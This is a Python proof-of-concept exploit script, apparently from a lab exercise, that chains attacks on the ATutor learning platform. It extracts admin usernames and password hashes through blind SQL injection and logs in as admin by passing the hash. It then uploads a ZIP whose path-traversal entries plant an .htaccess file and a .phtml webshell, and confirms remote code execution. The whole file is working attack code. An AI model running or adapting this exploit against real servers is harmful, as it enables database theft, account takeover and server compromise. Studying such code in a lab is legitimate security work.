# Chay tu thu muc POC (file poc.zip duoc tao tai day):
# cd ATutor/poc/chapter_02
# python poc_rce.py
# Hoac tu repo root:
# python ATutor/poc/chapter_02/poc_rce.py -t http://127.0.0.1:8009/ --proxy http://127.0.0.1:8080

import re
import urllib.parse
import argparse
import time
# pip install httpx[http2]
import httpx   # Thay vì requests
import hashlib
import zipfile
import io
from pathlib import Path

class Exploit:
    def __init__(self, target_url, proxy=None):
        self.url = target_url.rstrip('/')

        self.session = httpx.Client(
            http2=False,           # Bật HTTP/2
            timeout=30,           # Timeout 30s
            verify=False,         # Tắt SSL verify
            proxy=proxy,          # Proxy (1 string)
            follow_redirects=False # Tự động follow redirect
        )

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")

    def send_request(self, payload, follow_redirects=False):
        url_encode_payload = urllib.parse.quote_plus(payload, safe='')
        url = f"{self.url}/mods/_standard/social/index_public.php?q={url_encode_payload}"

        for attempt in range(10):
            try:
                res = self.session.get(url=url, follow_redirects=follow_redirects)
                return res
            except (httpx.RemoteProtocolError, httpx.ReadTimeout, httpx.ConnectError) as e:
                print(f"[!] Retry {attempt+1}/10: {e}")
                time.sleep(1)
        raise Exception("Failed after 10 retries")

    def send_payload(self, query, delay=0):
        """
        Boolean-based: gửi payload, trả về True nếu điều kiện SQL đúng.
        Dựa vào việc response có chứa 'Suggestions:' (hoặc 'Teacher  User')
        hay không.
        """
        res = self.send_request(payload=query)

        # Nếu điều kiện đúng -> server trả về trang có Suggestions
        # Nếu sai -> response khác (rỗng / không có Suggestions)
        return "Suggestions:" in res.text

    def find_string_length_data(self, query):
        """
        Tìm độ dài chuỗi bằng boolean-based (binary search).
        """
        length = 1
        while True:
            payload = f"AAAA')/**/or/**/(SELECT/**/length(({query})))>=/**/{length}#"
            result = self.send_payload(query=payload)

            if result:
                length += 1
                print(f"[*] Length = {length}")
            else:
                actual_length = length - 1
                print(f"[*] Actual length = {actual_length}")
                return actual_length

    def extract_string_data(self, string_length, query, delay=2):
        self.string_data = []

        for i in range(1, string_length + 1):
            low, high = 32, 126 # printable ASCII range

            while low <= high:
                mid = (low + high) // 2
                # ASCII(SUBSTRING({query}, {i}, 1 )) > '{mid}'
                payload = f"AAAA')/**/or/**/(SELECT/**/ASCII(SUBSTRING({query},/**/{i},/**/1/**/))/**/>/**/'{mid}')#"

                result_time_base = self.send_payload(
                    query=payload,
                    delay=delay
                )

                if result_time_base == True:
                    low = mid + 1   # ký tự > mid
                else:
                    high = mid - 1  # ký tự <= mid

            self.string_data.append(chr(low))
            print(f"[+] Position {i}: {chr(low)} -> {''.join(self.string_data)}")
        return ''.join(self.string_data)

    def get_token(self):
        url = f"{self.url}/login.php"
        res = self.session.get(url=url)
        token = re.search(
            r'hex_sha1\(hex_sha1\(document\.form\.form_password\.value\) \+ "([a-f0-9]+)"\)',
            res.text
        ).group(1)
        return token

    def sha1(self, s):
        return hashlib.sha1(s.encode()).hexdigest()

    def bypass_auth(self, hash_password, token, follow_redirects=False):
        url = f"{self.url}/login.php"
        form_password_hidden = self.sha1(hash_password + token)

        data = {
            "form_login_action": "true",
            "form_course_id": "0",
            "form_password_hidden": form_password_hidden,
            "p": "",
            "form_login": "admin",
            "form_password": "",
            "submit": "Login",
        }
        res = self.session.post(url=url, data=data, follow_redirects=follow_redirects)

        if "Logged in" in res.text:
            return None
        return res

    def create_zip_file(self, filename='poc.zip'):
        """
        Tạo file ZIP chứa:
        - .htaccess: bật handler PHP cho đuôi .phtml (Apache phải AllowOverride)
        - poc.phtml: webshell, đuôi .phtml vượt blacklist của ATutor
        - imsmanifest.xml với nội dung HỎNG
        → xml_parse() lỗi → die() → cleanup không chạy → file .phtml tồn tại
        """
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, 'w', zipfile.ZIP_DEFLATED) as z:
            # .htaccess trong cùng thư mục: AddType làm Apache thực thi .phtml.
            # Không map .phtml trong vhost; đây là bước vượt lớp bảo vệ phía server.
            z.writestr(
                '../../../../../../../../var/www/html/ATutor/mods/poc/.htaccess',
                'AddType application/x-httpd-php .phtml\n'
            )

            # PHP shell, đuôi .phtml không có trong blacklist của ATutor
            z.writestr(
                '../../../../../../../../var/www/html/ATutor/mods/poc/poc.phtml',
                '<?php phpinfo(); ?>'
            )
            # Entry 2: manifest HỎNG → die() → cleanup không chạy
            z.writestr('imsmanifest.xml', 'invalid xml!')

        with open(filename, 'wb') as f:
            f.write(buf.getvalue())
        print(f"[+] Created {filename}")
        return filename

    def import_test(self, zip_path='poc.zip', follow_redirects=False):
        """
        Upload ZIP qua chức năng Import Test.
        - Endpoint: /mods/_standard/tests/import_test.php
        - Form field: file (multipart/form-data) + submit_import
        - Response: "XML error: Not well-formed ..." (do imsmanifest.xml hỏng)
        nhưng file .phtml đã được extract và tồn tại trên đĩa.
        """
        url = f"{self.url}/mods/_standard/tests/import_test.php"

        zip_path = Path(zip_path)
        with zip_path.open('rb') as f:
            files = {
                "file": (zip_path.name, f, "application/x-zip-compressed"),
            }
            # Thêm field submit_import — form yêu cầu field này để xử lý import
            data = {
                "submit_import": "Import",
            }
            res = self.session.post(
                url=url,
                files=files,
                data=data,
                follow_redirects=follow_redirects
            )

        return res

    def check_rce(self, follow_redirects=False):
        """
        Truy cập file .phtml vừa upload để xác nhận RCE.
        """
        url = f"{self.url}/mods/poc/poc.phtml"
        res = self.session.get(url=url, follow_redirects=follow_redirects)
        return res


def main():
    parser = argparse.ArgumentParser(description="POC ATutor Authentication Bypass and RCE")
    parser.add_argument(
        "-t", "--target", default="http://127.0.0.1:8009/",
        help="Target URL (default: ATutor Docker lab http://127.0.0.1:8009/)",
    )
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()

    exploit_bot = Exploit(args.target, args.proxy)
    res = exploit_bot.send_request(
        payload="""AAAA')/**/or/**/(SELECT/**/1)=1#"""
    )
    print("[+] Debug:")
    print(res.status_code)
    print("\n".join(f"{k}: {v}" for k, v in res.headers.items()))
    print(res.text)

    #query = "(SELECT/**/database())"   # đổi query tùy ý
    #query = "(SELECT/**/GROUP_CONCAT(schema_name)/**/FROM/**/information_schema.schemata)"
    #query = "(SELECT/**/GROUP_CONCAT(table_name)/**/FROM/**/information_schema.tables/**/WHERE/**/table_schema='atutor')"
    #query = "(SELECT/**/GROUP_CONCAT(column_name)/**/FROM/**/information_schema.columns/**/WHERE/**/table_name='AT_admins'/**/AND/**/table_schema='atutor')"
    query = "(SELECT/**/GROUP_CONCAT(login,0x3a,password/**/SEPARATOR/**/0x7c7c)/**/FROM/**/atutor.AT_admins)"

    length = exploit_bot.find_string_length_data(query=query)
    print(f"[*] Length of query result = {length}")

    data = exploit_bot.extract_string_data(
        string_length=length,
        query=query
    )
    print(f"[+] Dumped: {data}")
    hash_password = data.split(':')[1]
    print(f"[+] Hash password: {hash_password}")
    token = exploit_bot.get_token()
    print(f"[+] Token: {token}")
    res_bypass_auth = exploit_bot.bypass_auth(hash_password, token, follow_redirects=True)
    if res_bypass_auth is None:
        print("[-] Login failed")
        return
    print(f"[+] Status code: {res_bypass_auth.status_code}")
    print(f"{res_bypass_auth.text}")

    # Luon ghi ZIP canh script, khong phu thuoc working directory dang dung.
    zip_path = exploit_bot.create_zip_file(str(Path(__file__).resolve().parent / 'poc.zip'))

    res_import = exploit_bot.import_test(zip_path=zip_path, follow_redirects=True)
    print(f"[+] Import status: {res_import.status_code}")
    print(f"[+] Import response (first 500 chars):")
    print(res_import.text[:500])

    # Kiểm tra RCE
    res_rce = exploit_bot.check_rce(follow_redirects=True)
    print(f"[+] RCE status: {res_rce.status_code}")
    if "phpinfo" in res_rce.text.lower() or "PHP Version" in res_rce.text:
        print("[+] RCE confirmed! phpinfo() accessible")
        print(f"[+] URL: {exploit_bot.url}/mods/poc/poc.phtml")
    else:
        print("[-] RCE not confirmed")
        print(res_rce.text[:500])


if __name__ == "__main__":
    main()
